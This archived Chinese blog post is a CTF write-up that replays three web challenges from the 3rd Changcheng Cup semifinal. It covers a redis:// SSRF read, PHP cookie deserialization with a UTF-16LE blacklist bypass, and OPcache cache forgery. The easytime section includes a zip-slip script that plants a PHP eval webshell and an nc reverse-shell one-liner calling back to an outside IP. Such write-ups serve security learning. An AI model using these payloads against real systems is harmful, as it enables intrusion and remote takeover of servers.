---
title: 第三届长城杯半决赛复现
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/05/30/di-san-jie-chang-cheng-bei-ban-jue-sai-fu-xian
published_at: '2026-05-30'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 第三届长城杯半决赛复现 前言 去下线的时候，有些题目没有打出来，赛后文件找不到了…
license: 版权归原作者所有
content_hash: sha256:8645bbe4bf29ce6ab54cdc60f251e57ec5a464375421489db005e230d9624e7e
---

> **原文标题**：第三届长城杯半决赛复现
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/05/30/di-san-jie-chang-cheng-bei-ban-jue-sai-fu-xian>
> **发布日期**：2026-05-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年5月30日2026年5月30日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# 第三届长城杯半决赛复现

## 前言

去下线的时候，有些题目没有打出来，赛后文件找不到了（当时似乎是直接删除了），导致后来想复现都没有题目了。现在发现有个一个平台收集了这些题目，然后还给我了环境，刚好就来打打吧。

## IntraBadge

[第三届长城杯半决赛 – Review::CTF](https://gz.imxbt.cn/games/36/challenges#1411-IntraBadge)

当时在比赛现场没有做出来，现在终于理解了，主要是自己对于代码的审计能力太弱了。

先看我们可控输入的地方：

![image-20260524191214367](./images/02.webp)

从网页来看，用户可控输入的地方是这个头像，点击编辑之后进入路由`/template`,然后可以编辑：

```js
<div class="badge">
  <div class="badge-left">
    <div class="avatar">
      {% if avatar_ok %}
        *[图片缺失]*
      {% else %}
        <div class="avatar-ph">No Avatar</div>
      {% endif %}
    </div>
  </div>
  <div class="badge-right">
    <div class="title">{{ name }}</div>
    <div class="sub">IntraBadge · Internal</div>
    <div class="meta">Last refresh: {{ avatar_updated or "never" }}</div>
  </div>
</div>
```

我们回到代码部分,`app.py`首先导入了第三方库，还有`utils.py`当中的一些函数，我们先去研究这个库（`utils.py`）：

```python
def get_redis() //做了链接数据库的作用
```

重点看：

```python
def fetch_resource(url: str, timeout: float = 2.0):
    u = urlparse((url or "").strip())
    scheme = (u.scheme or "").lower()

    if scheme in ("http", "https"):
        resp = requests.get(url, timeout=timeout, allow_redirects=True)
        ctype = resp.headers.get("Content-Type", "application/octet-stream")
        data = (resp.content or b"")[:200000]
        return data, ctype, {"scheme": scheme, "status": resp.status_code}

    if scheme == "redis":
        host = u.hostname or "127.0.0.1"
        port = u.port or 6379
        path = (u.path or "/").lstrip("/")
        parts = path.split("/", 1)
        db = int(parts[0]) if parts and parts[0].isdigit() else 0
        key = parts[1] if len(parts) > 1 else ""

        r = redis.Redis(host=host, port=port, db=db, socket_timeout=1)
        val = r.get(key) or b""
        return val[:200000], "application/octet-stream", {"scheme": "redis", "db": db, "key": key}
```

这个函数，传入`ur`l,从代码层面来看支持：`htpps,http`和`redis`。当`url`的协议是`redis`时，没有过滤，使得可以任意读取数据库当中的内容，即关键体现在：

```python
 r = redis.Redis(host=host, port=port, db=db, socket_timeout=1)
        val = r.get(key) or b""
```

创建一个 `Redis`客户端对象 `r`，`host=host, port=port` 指定连接哪台`Redi`s，`db=db`指定用哪个逻辑库，比如 `0、1`，`socket_timeout=1`表示网络读写超时 1 秒，防止卡死,

`r.get(key)` 去 `Redis` 里读键 `key`的值，如果这个键存在，通常会返回它的内容，类型一般是 `bytes`，如果键不存在，`r.get(key)` 会返回 `None`，`or b""`的意思是：如果前面拿到的是 `None`或空值，就改成空字节串`b""`

`key`的值就是我们可控的输入,

好的，那么接下来看继续看`app.py`,看到了前端可编辑的模板部分的函数，就是用户的可编辑模板：

```python
def _get_tpl(user):
    k = f"tpl:{user}"
    if not rdb.exists(k):
        rdb.set(
            k,
            """
<div class="badge">
  <div class="badge-left">
    <div class="avatar">
      {% if avatar_ok %}
        *[图片缺失]*
      {% else %}
        <div class="avatar-ph">No Avatar</div>
      {% endif %}
    </div>
  </div>
  <div class="badge-right">
    <div class="title">{{ name }}</div>
    <div class="sub">IntraBadge · Internal</div>
    <div class="meta">Last refresh: {{ avatar_updated or "never" }}</div>
  </div>
</div>
""",
        )
    return (rdb.get(k) or b"").decode("utf-8", "ignore")
```

这个函数按照用户来将模板写入数据库。

找到编辑用户模板的路由：

```python
@app.get("/template")
def template_edit():
    user = _get_user()
    tpl = _get_tpl(user)
    return render_template("template.html", user=user, tpl=tpl)
```

作用是把后端数据渲染到模板`template.html`

下面这段是从网页提交的表单当中提取`tpl`，截取不超过5000字符。然后存入数据库。

```python
@app.post("/template")
def template_save():
    user = _get_user()
    tpl = request.form.get("tpl", "") or ""
    rdb.set(f"tpl:{user}", tpl[:5000])
    return redirect(url_for("preview"))
```

再来看：

```python
    def avatar_raw_text():
        try:
            return (avatar_data[:2000]).decode("utf-8", "ignore")
        except Exception:
            return ""

    def avatar_raw_b64():
        return base64.b64encode(avatar_data[:5000]).decode("ascii", "ignore")

    try:
        rendered = render_user_template(
            tpl,
            name=user,
            avatar_url=avatar_url,
            avatar_ok=avatar_ok,
            avatar_ctype=avatar_ctype or "",
            avatar_updated=avatar_updated or "",
            avatar_size=len(avatar_data),
            avatar_raw_text=avatar_raw_text,
            avatar_raw_b64=avatar_raw_b64,
        )
```

avatar_raw_text()和avatar_raw_b64()返回数据库中头像的原始数据。然后渲染在模板上。

审计到这里基本有思路了，url是从模板`dashboard.html`提取，然后传入。

![image-20260524204827079](./images/03.webp)

到这里基本利思路就有了：

url可控-> fetch_resource()函数在路由/avatar/refresh被调用读取数据->数据被传入用户操控的模板->读取flag

![image-20260524205049560](./images/04.webp)

首先在dashborad修改url成：redis://127.0.0.1:6379/0/flag

然后修改模板：

```js
<div class="badge">
  <div class="badge-left">
    <div class="avatar">
      {% if avatar_ok %}
        *[图片缺失]*
      {% else %}
        <div class="avatar-ph">No Avatar</div>
      {% endif %}
    </div>
  </div>
  <div class="badge-right">
    <div class="title">{{ name }}</div>
    <div class="sub">IntraBadge · Internal</div>
    <div class="meta">Last refresh: {{ avatar_updated or "never" }}</div>
  </div>
</div>
```

将”No Avatar”修改成{{avatar_raw_text()}}来血染原始数据，将表单url修改成：redis://127.0.0.1:6379/0/flag

然后刷新一下，即可看到头像出现了flag。

## MediaDrive

我大致审计完成，代码当中对后缀进行限制，然后预览那个地方也是对文件名称进行黑名单处理，donwload.php那里，用户可控f和/var/www/html/uploads/进行拼接，这里没有进行黑名单，preview这里，存在黑名单，但是内容读取时使用file_get_contents函数，basepath也被锁死了/var/www/html/uploads/。所以目前的思路就是文件路径穿越，但是preview这里又黑名单，download.php这边没有。第二个思路：svg可以是xml解析，或许可以调用外部实体漏洞读取flag。

好吧，我看错了，白名单里没有svg。xee这条路行不通。

先看看donwload.php:

download.php 这里其实有兜底：

```php
$real = realpath($path);
$uploadsReal = realpath($uploadsDir);
if ($real === false || $uploadsReal === false || strpos($real . DIRECTORY_SEPARATOR, $uploadsReal . DIRECTORY_SEPARATOR) !== 0) {
    http_response_code(404);
    echo "Not found";
    exit;
}
```

在if函数里面使用了strpos来验证传入的f参数中的路径是否出现/var/www/html/uploads/。所以普通 ../ 穿越基本会被 realpath + uploads 前缀检查拦掉。

来看看preview.php：

```php
$user = null;
if (isset($_COOKIE['user'])) {
    $user = @unserialize($_COOKIE['user']);
}
if (!$user instanceof User) {
    $user = new User("guest");
    setcookie("user", serialize($user), time() + 86400, "/");
}
```

首先对user进行了反序列化，然后再判断是不是User的一个实力对象。`if (!$user instanceof User)`的意思就是不是User的实力对象就初始化user使得user是User的实力对象。

我们看看这个类User:

```php
class User {
    public string $name = "guest";
    public string $encoding = "UTF-8";
    public string $basePath = "/var/www/html/uploads/";

    public function __construct(string $name = "guest") {
        $this->name = $name;
    }
}
```

重点在于成员属性都是公共变量，所以我们可以在反序列的时候对user进行修改。

`preview.php`往下看：

```php
if (preg_match('/flag|\/flag|\.\.|php:|data:|expect:/i', $rawPath)) {
    http_response_code(403);
    echo "Access denied";
    exit;
}

$convertedPath = @iconv($user->encoding, "UTF-8//IGNORE", $rawPath);
if ($convertedPath === false || $convertedPath === "") {
    http_response_code(500);
    echo "Conversion failed";
    exit;
}

$content = @file_get_contents($convertedPath);
```

首先进行黑名单过滤，然后进入`$convertedPath = @iconv($user->encoding, "UTF-8//IGNORE", $rawPath);`

这一步，主要是要知道iconv()函数：

iconv() 的语法是：

```
iconv(源编码, 目标编码, 字符串)
```

所以这里等价于：

```
iconv("用户在User类里面定义的编码", "UTF-8//IGNORE", $rawPath);
```

它的意思是：

```
把 $rawPath 当成 IBM037 编码的字符串，然后转换成 UTF-8
```

所以到这里思路就是：

修改user成为User类的一个对象，然后对其中的`$encoding`和`$basePath`进行修改，序列化传入->传入的f参数要进行除UTF-8编码绕过黑名单->读取flag。

最后的payload:

```php
<?php

class User {
    public string $name = "guest";
    public string $encoding = "UTF-16LE";
    public string $basePath = "";
}

$user = new User();
echo serialize($user);
```

```php
O:4:"User":3:{s:4:"name";s:5:"guest";s:8:"encoding";s:8:"UTF-16LE";s:8:"basePath";s:0:"";}
```

```bash
O%3A4%3A%22User%22%3A3%3A%7Bs%3A4%3A%22name%22%3Bs%3A5%3A%22guest%22%3Bs%3A8%3A%22encoding%22%3Bs%3A8%3A%22UTF-16LE%22%3Bs%3A8%3A%22basePath%22%3Bs%3A0%3A%22%22%3B%7D
```

然后

```bash
f = %2F%00%66%00%6C%00%61%00%67%00
```

![image-20260525101236488](./images/05.webp)

## easytime

这边审计完后台url部分，得出可以访问内网apche的php服务，然后也能读取附件当中存在的php文件，然后文件解压，留言板没有实际功能。一开始知道apche在80端口，然后我认为flag藏在phpinfo但是事实上没有那么简单。

预期解法与OPache有关，这也是为什么附件会给php.ini-development,在该文件当中找到了OPache的配置是可用的。

![image-20260525212023127](./images/06.webp)

Opache是php中一个生成缓存文件的拓展，当我们访问一个php文件时，他会产生一个缓存文件，下次访问该php文件时，就会直接根据缓存文件回显页面，同时也得知工作目录在/tmp

![](./images/07.webp)

所以想要rce，我们就得覆盖掉生成的bin文件

做法参考：[php Opcache插件进行RCE – Zer0peach can’t think](https://zer0peach.github.io/2024/01/17/php-Opcache%E6%8F%92%E4%BB%B6%E8%BF%9B%E8%A1%8CRCE/)

![okk](./images/08.webp)

根据博客当中的做法我们可以计算出文件路径：

然后结合我们自己的题目环境就是

```
<?php
var_dump(md5("8.2.6API420220829,NTSBIN_4888(size_t)8\002"));
```

```bash
string(32) "c09afafe99cf0fe48fe235866c2fc4cd"
```

然后就是伪造的问题了，有一个简单的方法就是在启动一个docker，把里面`index.php`改成木马然后访问拿缓存文件

然后缓存文件要改两个地方，一个`systemid`和时间戳,得小端序倒着写！

基本思路有了，但是现在复现需要去构建文件，待续未完。

此题除了这种方法还有另外一中解法，就是插件上传那里，下面的代码是压缩包上传之后的处理函数：

```python
def safe_upload(zip_path: Path, dest_dir: Path) -> list[str]:
    with zipfile.ZipFile(zip_path, 'r') as z:
        for info in z.infolist():
            target = os.path.join(dest_dir, info.filename)
            if info.is_dir():
                os.makedirs(target, exist_ok=True)
            else:
                os.makedirs(os.path.dirname(target), exist_ok=True)
                with open(target, 'wb') as f:
                    f.write(z.read(info.filename))
```

先补充一点知识：

**`ZipInfo` 对象**：zip 文件内部有一个”中央目录”，记录了每个文件/文件夹的元信息。每个 `ZipInfo` 包含：

| 属性 | 含义 | 谁控制的 |
| --- | --- | --- |
| `info.filename` | 条目在 zip 内的路径名 | **攻击者完全控制** |
| `info.file_size` | 原始文件大小 | 攻击者控制 |
| `info.is_dir()` | 是否为目录 | 由 filename 是否以 `/` 结尾决定 |

可以看出，函数直接掉os.path.join没有对zip文件内的文件名称进行检查，这导致能发生路径穿越。

咱们可以写一个脚本去创建这个路径穿越的zip:

```python
import zipfile
import os

def create_zip_file(zip_file_name, single_file_information):
    with zipfile.ZipFile(zip_file_name, 'w') as zip_file:
        zip_file.write(single_file_information[0], single_file_information[1])

def create_shell_file():
    with open('shell.php','w',encoding='utf-8') as f:
        f.write("<?php @eval($_POST['cmd']); ?>")

def main():
    create_shell_file()
    zip_file_name = 'exp.zip'
    single_file_information = ['shell.php','../../html/shell.php']
    create_zip_file(zip_file_name, single_file_information)
    os.remove('shell.php')
if __name__ =='__main__':
    main()
```

172.21.60.124

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 172.21.60.124 443 >/tmp/f
```

![image-20260530163247959](./images/09.webp)

![image-20260530164205021](./images/10.webp)

![image-20260530164241637](./images/11.webp)

![image-20260530164302555](./images/12.webp)

![image-20260530164320761](./images/13.webp)

![image-20260530164400753](./images/14.webp)

![image-20260530164411090](./images/15.webp)

![image-20260530193905599](./images/16.webp)

[第三届长城杯半决赛复现](https://grrchmy.cn/2026/05/30/di-san-jie-chang-cheng-bei-ban-jue-sai-fu-xian/)
<https://grrchmy.cn/2026/05/30/di-san-jie-chang-cheng-bei-ban-jue-sai-fu-xian/>

作者
:   清屿

发布于
:   2026年5月30日

更新于
:   2026年5月30日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#长城杯](https://grrchmy.cn/tag/%e9%95%bf%e5%9f%8e%e6%9d%af/)
